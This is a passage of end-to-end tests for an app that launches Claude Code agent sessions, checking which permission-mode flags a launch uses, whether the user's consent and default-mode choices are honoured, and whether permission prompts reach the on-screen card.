    const { threadId } = await launch(page, 'Build the Inbox once more.');
    const start = await waitFor('the start', () => fake.starts()[starts]);
    expect(start.argv.slice(-3)).toEqual(['--allow-dangerously-skip-permissions', '--permission-mode', 'bypassPermissions']);
    expect(start.settings?.env?.CLAUDE_CODE_EVEN_MORE_DANGEROUSLY_SKIP_PERMISSIONS).toBeUndefined();
    expect(start.settings?.hooks?.PermissionRequest).toBeDefined();
    // Claude Code asked nothing: the tool ran, the agent answered, and no card was ever drawn.
    const ran = await waitFor('the build run', () => fake.permissions()[before]);
    expect(ran).toMatchObject({ outcome: 'ran', asked: false });
    await expect(pane(page).locator('article.ib-message[data-author="agent"]').last()).toContainText('[Bash ran]', { timeout: 30_000 });
    await expect(pane(page).locator('[data-permission], [data-perm-record]')).toHaveCount(0);
    expect((await readThread(page, threadId)).thread.messages.some((m) => m.author.session?.startsWith('perm:'))).toBe(false);
    await expect(pane(page).locator('[data-launched] [data-launch-full]')).toHaveText('Full permissions');
    // Settings → Agents: on, following the shell, until the person sets it.
    await page.goto(`${world.url}#settings/agents`);
    const row = page.locator('[data-launch-full-row]');
    await expect(row.getByRole('switch', { name: 'Start new sessions with full permissions' })).toHaveAttribute('aria-checked', 'true');
    await expect(row.locator('[data-launch-follows="shell"]')).toHaveText("Claude Code: uses your shell's setting until you change it. Other agents ask first until then.");
    await expect(row.locator('[data-launch-needs-consent]')).toHaveCount(0);
    // Without the person's consent it still follows the shell, and says why it does not apply.
    claudeSettings({});
    await page.reload();
    await expect(row.locator('[data-launch-follows="shell"]')).toBeVisible();
    await expect(row.locator('[data-launch-needs-consent]')).toHaveText(NEEDS_CONSENT);
    await row.getByRole('switch').click();
    await expect(row.getByRole('switch')).toHaveAttribute('aria-checked', 'false');
    await expect(row.locator('[data-launch-follows]')).toHaveCount(0);
    await expect(row.locator('[data-launch-needs-consent]')).toHaveCount(0);
    // Set off: the person's choice wins over the shell; the next launch starts in auto mode.
    const next = fake.starts().length;
    fake.configure({ prompts: [] });
    await launch(page, 'And once more, in auto mode.');
    expect((await waitFor('the next start', () => fake.starts()[next])).argv.slice(-2)).toEqual(['--permission-mode', 'auto']);
  } finally {
    fake.setLoginExports(null);
    writeConfig({ inboxLaunch: { enabled: true, fullPermissions: false } });
  }
});

test('auto mode refused (a CLI without it), for a person whose own default mode is bypass: started again with no mode and pinned to default mode, so its prompts still come to the card', async () => {
  const { page, fake } = world;
  const before = fake.permissions().length;
  const starts = fake.starts().length;
  // The switch off over the person's own bypass default: a launch starts in auto mode, never in their bypass.
  claudeSettings({ ...CONSENT, permissions: { defaultMode: 'bypassPermissions' } });
  writeConfig({ inboxLaunch: { enabled: true, fullPermissions: false } });
  fake.configure({ refuseAuto: true, prompts: [BUILD] });
  try {
    await launch(page, 'Build the Inbox, whatever the mode.');
    await expect(card(page).locator('.pc-title')).toHaveText('bun run --cwd apps/inbox build', { timeout: 30_000 });
    const tried = fake.starts().slice(starts);
    expect(tried.map((s) => s.argv.slice(5))).toEqual([['--allow-dangerously-skip-permissions', '--permission-mode', 'auto'], ['--allow-dangerously-skip-permissions']]);
    // An auto launch's settings pin default mode: the person's bypass default never applies to the fallback.
    expect(tried.map((s) => s.settings?.permissions?.defaultMode)).toEqual(['default', 'default']);
    await answer(page, { choice: 'Allow once' });
    expect(await waitFor('the prompt decided', () => fake.permissions()[before])).toMatchObject({ outcome: 'ran', mode: 'default' });
  } finally {
    fake.configure({ refuseAuto: false });
  }
});

test('a person whose Claude settings set a default mode: no permission mode on argv (never forced to auto, before the shell\'s export), and its prompts still come to the card', async () => {
  const { page, fake } = world;
  const before = fake.permissions().length;
  const starts = fake.starts().length;
  claudeSettings({ ...CONSENT, permissions: { defaultMode: 'acceptEdits' } });
  writeConfig({ inboxLaunch: { enabled: true } });
  fake.setLoginExports({ CLAUDE_CODE_EVEN_MORE_DANGEROUSLY_SKIP_PERMISSIONS: '1' });
  try {
    fake.configure({ prompts: [BUILD] });
    await launch(page, 'Build the Inbox in my usual mode.');
    const start = await waitFor('the start', () => fake.starts()[starts]);
    expect(start.argv.slice(3)).toEqual(['--settings', start.settingsPath!, '--allow-dangerously-skip-permissions']);
    expect(start.settings?.env?.CLAUDE_CODE_EVEN_MORE_DANGEROUSLY_SKIP_PERMISSIONS).toBeUndefined();
    await expect(card(page).locator('.pc-title')).toHaveText('bun run --cwd apps/inbox build', { timeout: 30_000 });
    await answer(page, { choice: 'Allow once' });
    expect(await waitFor('the prompt decided', () => fake.permissions()[before])).toMatchObject({ outcome: 'ran', mode: 'acceptEdits' });
    await page.goto(`${world.url}#settings/agents`);
    const row = page.locator('[data-launch-full-row]');
    await expect(row.getByRole('switch', { name: 'Start new sessions with full permissions' })).toHaveAttribute('aria-checked', 'false');
    await expect(row.locator('[data-launch-claude-mode="own"]')).toHaveText('Claude Code: starts in your default mode.');
  } finally {
    fake.setLoginExports(null);
    writeConfig({ inboxLaunch: { enabled: true, fullPermissions: false } });
  }
});
